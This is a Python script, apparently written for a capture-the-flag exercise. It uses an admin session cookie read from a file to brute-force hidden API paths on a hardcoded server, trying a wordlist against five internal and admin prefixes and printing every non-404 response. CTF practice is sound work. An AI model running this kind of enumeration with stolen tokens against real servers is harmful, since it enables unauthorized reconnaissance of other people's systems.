import time,urllib.request,urllib.error
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
words=["room","rooms","decision","decisions","decision-room","decision-maker","deciders","board","boardroom","warroom","war-room","situation-room","control-room","command-center","backoffice","admin","flag","flags","secret","secrets","ledger","proof","verify","validate","session","sessions","me","whoami","invite","invites","accept","enter","access","grant","redeem","claim","unlock","join","welcome","home","index","dashboard","panel","console","status","health","config","state","users","operators","staff","exec","executive","hq","council","chamber","vault","sanctum","inner","key","keys","token","tokens","sign","mint","issue","preview","render","warmup","cache","upstreams","logs","audit","notes","data","records","list","all","current","live","active","main","default","main-room","great-room","inner-room","control","command","operations","ops","directors","owners","founders","principals","trustees","stewards","chair","ceo","president","briefing-room","conference-room","meeting-room","war-cabinet"]
prefixes=["/api/internal/","/api/admin/","/api/backoffice/","/api/decisions/","/api/room/"]
print("words",len(words),"prefixes",len(prefixes),"total",len(words)*len(prefixes),flush=True)
def get(p):
    req=urllib.request.Request(B+p, headers={"Cookie":"ct_session="+ADMIN})
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, r.read(300)
    except urllib.error.HTTPError as e: return e.code, e.read(300)
    except Exception as e: return -1, str(e)[:80].encode()
hits=0; n=0
for pre in prefixes:
    for w in words:
        p=pre+w
        st,b=get(p)
        n+=1
        if st!=404 and b"404 Not Found" not in b and st!=-1:
            print("HIT",st,p,len(b),b[:250],flush=True); hits+=1
        time.sleep(0.42)
    print("done prefix",pre,n,flush=True)
print("DONE hits",hits)
